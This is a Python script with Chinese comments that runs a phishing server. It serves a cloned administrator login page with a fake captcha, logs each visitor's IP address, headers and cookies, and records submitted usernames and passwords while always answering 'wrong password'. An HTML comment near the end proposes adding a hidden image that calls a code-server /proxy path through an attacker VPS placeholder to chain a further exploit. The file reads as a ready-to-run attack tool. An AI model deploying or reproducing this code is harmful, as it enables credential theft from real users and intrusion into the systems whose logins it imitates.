#!/usr/bin/env python3
"""最小诱饵监听器：克隆登录页 + 假验证码 + 全字段记录。

用法：改 PAGE/LOG/端口后 python3 bait_listener.py
自测：curl -H 'Cookie: test=1' -d 'username=a&password=b' http://127.0.0.1:8899/admin/login
"""
import http.server, socketserver, datetime, json, random

LOG = '/tmp/bait_listener.log'
PORT = 8899

PAGE = """<!DOCTYPE html><html lang="zh-cn"><head><meta charset="utf-8">
<title>管理员登录</title>
<style>
body{margin:0;font-family:"Microsoft YaHei",Arial,sans-serif;background:#fff;color:#333}
.nav{background:#f8f8f8;border-bottom:1px solid #e7e7e7;height:50px}
.nav .brand{float:left;padding:15px;font-size:18px;color:#777;text-decoration:none}
.wrap{padding-top:70px}
.panel{max-width:560px;margin:0 auto;border:1px solid #337ab7;border-radius:4px}
.panel-h{background:#337ab7;color:#fff;padding:10px 15px}
.panel-b{padding:20px}
.ig{display:flex;margin-bottom:14px}
.ig .add{background:#eee;border:1px solid #ccc;border-right:0;padding:10px 12px;color:#555}
.ig input{flex:1;padding:10px 12px;border:1px solid #ccc;font-size:15px}
.btn{width:100%;background:#337ab7;color:#fff;border:0;padding:12px;font-size:16px;cursor:pointer}
.err{color:#a94442;margin-top:10px;display:none}
</style></head><body>
<div class="nav"><a class="brand" href="./">Cloud</a></div>
<div class="wrap"><div class="panel"><div class="panel-h">管理员登录</div><div class="panel-b">
<form id="f">
<div class="ig"><span class="add">U</span><input name="username" placeholder="用户名" required></div>
<div class="ig"><span class="add">P</span><input name="password" type="password" placeholder="密码" required></div>
<div class="ig"><span class="add">C</span><input name="code" placeholder="验证码" required>
<img src="/admin/verifycode" height="42" onclick="this.src='/admin/verifycode?r='+Math.random()"></div>
<button class="btn" type="submit">立即登录</button>
<div class="err" id="e"></div>
</form></div></div></div>
<script>
document.getElementById('f').addEventListener('submit',function(ev){
 ev.preventDefault();
 fetch('/admin/login',{method:'POST',body:new URLSearchParams(new FormData(this))})
  .then(r=>r.json()).then(j=>{var e=document.getElementById('e');e.style.display='block';e.textContent=j.msg||'用户名或密码错误';})
  .catch(()=>{var e=document.getElementById('e');e.style.display='block';e.textContent='用户名或密码错误';});
});
</script>
<!-- 需要叠加其它漏洞时在此加隐藏 img，例如 code-server /proxy： -->
<!-- <img src="http://CS_HOST:PORT/proxy/x@VPS:PORT/c.gif" width="1" height="1" style="display:none"> -->
</body></html>"""

GIF = b'GIF89a\x01\x00\x01\x00\x00\x00\x00;'


def captcha_svg():
    chars = ''.join(random.choice('ABCDEFGHJKMNPQRSTUVWXYZ23456789') for _ in range(4))
    svg = ('<svg xmlns="http://www.w3.org/2000/svg" width="100" height="38">'
           '<rect width="100" height="38" fill="#f5f5f5"/>'
           '<text x="8" y="27" font-size="22" font-family="Arial" fill="#333" letter-spacing="4">%s</text></svg>') % chars
    return svg.encode()


class H(http.server.BaseHTTPRequestHandler):
    def log(self, line):
        with open(LOG, 'a') as f:
            f.write(line + '\n')

    def do_GET(self):
        p = self.path.split('?')[0]
        self.log(f'{datetime.datetime.utcnow().isoformat()} IP={self.client_address[0]} GET {self.path} '
                 f'UA={self.headers.get("User-Agent")} REF={self.headers.get("Referer")} '
                 f'XFF={self.headers.get("X-Forwarded-For")} COOKIE={self.headers.get("Cookie")}')
        if p.lower().endswith(('.gif', '.png', '.jpg', '.jpeg', '.ico', '.bmp')):
            b = GIF
            self.send_response(200); self.send_header('Content-Type', 'image/gif')
        elif p.startswith('/admin/verifycode'):
            b = captcha_svg()
            self.send_response(200); self.send_header('Content-Type', 'image/svg+xml')
        else:
            b = PAGE.encode()
            self.send_response(200); self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.send_header('Content-Length', str(len(b))); self.end_headers(); self.wfile.write(b)

    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0))
        b = self.rfile.read(n)
        self.log(f'{datetime.datetime.utcnow().isoformat()} IP={self.client_address[0]} POST {self.path} '
                 f'UA={self.headers.get("User-Agent")} REF={self.headers.get("Referer")} '
                 f'COOKIE={self.headers.get("Cookie")} BODY={b.decode("utf-8", "ignore")}')
        resp = json.dumps({'code': -1, 'msg': '用户名或密码错误'}).encode()
        self.send_response(200); self.send_header('Content-Type', 'application/json;charset=utf-8')
        self.send_header('Content-Length', str(len(resp))); self.end_headers(); self.wfile.write(resp)

    def log_message(self, *a):
        pass


socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(('0.0.0.0', PORT), H) as s:
    s.serve_forever()
